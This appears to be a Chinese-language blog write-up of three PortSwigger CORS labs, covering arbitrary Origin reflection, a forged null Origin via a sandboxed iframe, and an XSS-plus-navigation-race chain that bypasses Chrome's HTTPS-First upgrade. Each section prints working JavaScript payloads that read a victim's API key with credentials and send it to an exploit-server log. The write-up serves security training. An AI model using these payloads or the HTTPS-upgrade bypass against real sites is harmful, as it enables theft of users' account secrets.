+++
title = "PortSwigger CORS Labs 通关笔记"
date = 2026-12-14T01:55:00+08:00
draft = false
tags = ["PortSwigger", "CORS", "Web安全"]
categories = ["渗透测试"]
summary = "PortSwigger CORS 3 个 Labs 通关记录：任意 Origin 反射、sandbox iframe 构造 null Origin，以及 trusted insecure protocols 下借助 HTTP 子域 XSS 和 PendingEntry 竞态绕过 Chrome HTTPS 升级。"
ShowToc = true
TocOpen = false
+++

> 环境：Burp Suite Community Edition · 靶场：PortSwigger Web Security Academy ｜ 进度：3/3

## 写在前面

这篇记录 PortSwigger **CORS** 主题的 3 个 Lab。前两题都是 CORS 配置错误导致敏感数据可以被跨域读取：第一题信任任意 Origin，第二题信任 `null`。第三题把 CORS 和 HTTP 子域上的 XSS 串起来，还需要处理 Chrome 对 HTTP 的自动升级。

## 实验清单

| # | 实验 | 状态 |
|---|------|------|
| 1 | CORS vulnerability with basic origin reflection | ✅ |
| 2 | CORS vulnerability with trusted null origin | ✅ |
| 3 | CORS vulnerability with trusted insecure protocols | ✅ |

---

## 1. CORS vulnerability with basic origin reflection

![01.png](01.png)

进入题目，登录 `wiener:peter` 后，在账户页面可以看到 API key：

![02.png](02.png)

查看页面源码，可以确认 API key 是通过 `/accountDetails` 获取的：

![03.png](03.png)

在 Burp 中查看这个请求的响应，发现返回了：

```http
Access-Control-Allow-Credentials: true
```

同时 `Access-Control-Allow-Origin` 会跟随请求里的 `Origin` 变化，说明服务端信任任意来源：

![04.png](04.png)

在 exploit server 中构造页面，让受害者浏览器带着 Cookie 请求 `/accountDetails`，再把响应外带到日志：

```html
<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true);
req.withCredentials = true;
req.send();

function reqListener() {
    location = 'https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key=' + this.responseText;
}
</script>
```

![05.png](05.png)

点击 **Store**，再点击 **Deliver exploit to victim**，在 Access log 中可以看到带管理员 API key 的请求：

![06.png](06.png)

这里的核心是 `withCredentials = true` 加上服务端反射任意 Origin，并允许携带凭据，浏览器就会把跨域响应交给 JS。

## 2. CORS vulnerability with trusted null origin

![07.png](07.png)

登录后账户页面和上一题相同：

![08.png](08.png)

直接请求 `/accountDetails` 时，响应里有 `Access-Control-Allow-Credentials: true`，但因为没有带 `Origin`，所以没有 `Access-Control-Allow-Origin`：

![09.png](09.png)

使用上一题相同的 payload 攻击时无法生效：

![10.png](10.png)

观察请求和响应，`Origin` 是 exploit server 的地址，但响应中没有 `Access-Control-Allow-Origin`，说明该接口不信任这个来源：

![11.png](11.png)

根据题目提示，需要让请求的 `Origin` 变成 `null`。这里使用带 `sandbox` 的 iframe，并通过 `data:text/html` 加载脚本；沙箱没有 `allow-same-origin`，所以脚本的 Origin 是 `null`：

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html,<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true);
req.withCredentials = true;
req.send();

function reqListener() {
    location = 'https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key=' + this.responseText;
}
</script>"></iframe>
```

![12.png](12.png)

发送后，在 Access log 中可以看到外带的数据：

![13.png](13.png)

## 3. CORS vulnerability with trusted insecure protocols

![14.png](14.png)

题目说明服务端信任所有子域，并且不区分协议。根据提示，需要先在子域上找到可以注入 JS 的点。在查看库存的功能里，`productId` 存在 XSS：

![15.png](15.png)

一开始的思路和前面一样：把 XHR payload 编码后放进 `productId`，再用 `location.href` 跳到 HTTP 的 stock 子域：

```html
<script>
location.href = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=...&storeId=1";
</script>
```

![16.png](16.png)

在本地用 **View exploit** 可以成功，日志里能看到自己的 API key：

![17.png](17.png)

但点击 **Deliver exploit to victim** 后没有返回数据，日志里只有 `/deliver-to-victim` 和 `/exploit/`：

![18.png](18.png)

原因是 Chrome 154+ 默认开启 HTTPS-First，会把 `http://stock...` 自动升级为 `https://stock...`。而 stock 子域使用的是 `*.web-security-academy.net` 证书，通配符只覆盖一层子域；`stock.YOUR-LAB-ID.web-security-academy.net` 有两层，证书域名不匹配，HTTPS 无法正常加载，XSS 也就不会执行。

把 `http://` 改成 `https://` 也不行：TLS 证书校验仍然失败，页面 JS 没有忽略证书错误的选项。

官方后来更新了这个 Lab 的 payload，利用浏览器导航中的 **PendingEntry 竞态**：

1. 先 `window.open(xss)` 访问一次 HTTP stock 页面，让 Chrome 记录这个 URL 的 HTTPS 升级失败；
2. 3 秒后把 popup 导航回 `/exploit?race`；
3. 在 popup 里创建 iframe，先加载 `/exploit?a`，再导航到 `/exploit?b`；
4. iframe 加载完成后，顶层跳转到 XSS URL，同时 iframe 执行 `history.back()`；
5. `history.back()` 在 tab 的 `PendingEntry` 里留下 back/forward 导航；HTTPS 升级拦截器看到这个 pending entry，跳过升级；而 navigation throttle 检查的是顶层导航自身的 transition，认为它不是 back/forward，因此也不会弹出“继续访问 HTTP”的警告；
6. stock 页面最终以 HTTP 加载，XSS 执行，读取 `/accountDetails` 并外带。

完整 payload：

```html
<script>
    var xss = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1";
    if (window == top && location.search == '?race') {
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {
            setTimeout(function() {
                f.onload = function() {
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                };
                f.contentWindow.location = '/exploit?b';
            }, 50);
        };
    } else if (window == top) {
        var w = window.open(xss);
        setTimeout(function() { w.location = '/exploit?race'; }, 3000);
    }
</script>
```

![19.png](19.png)

将 payload 里的 `YOUR-LAB-ID` 和 `YOUR-EXPLOIT-SERVER-ID` 换成当前 Lab 的值，点击 **Store** 后交付给受害者。Access log 中可以看到 `/exploit?race`、`/exploit?a`、`/exploit?b`，以及最终的 `/log?key=...`：

![20.png](20.png)

这一步依赖 popup，测试时记得允许 exploit server 弹窗。这个竞态不是 100% 稳定，如果第一次没有成功，可以再交付一次。
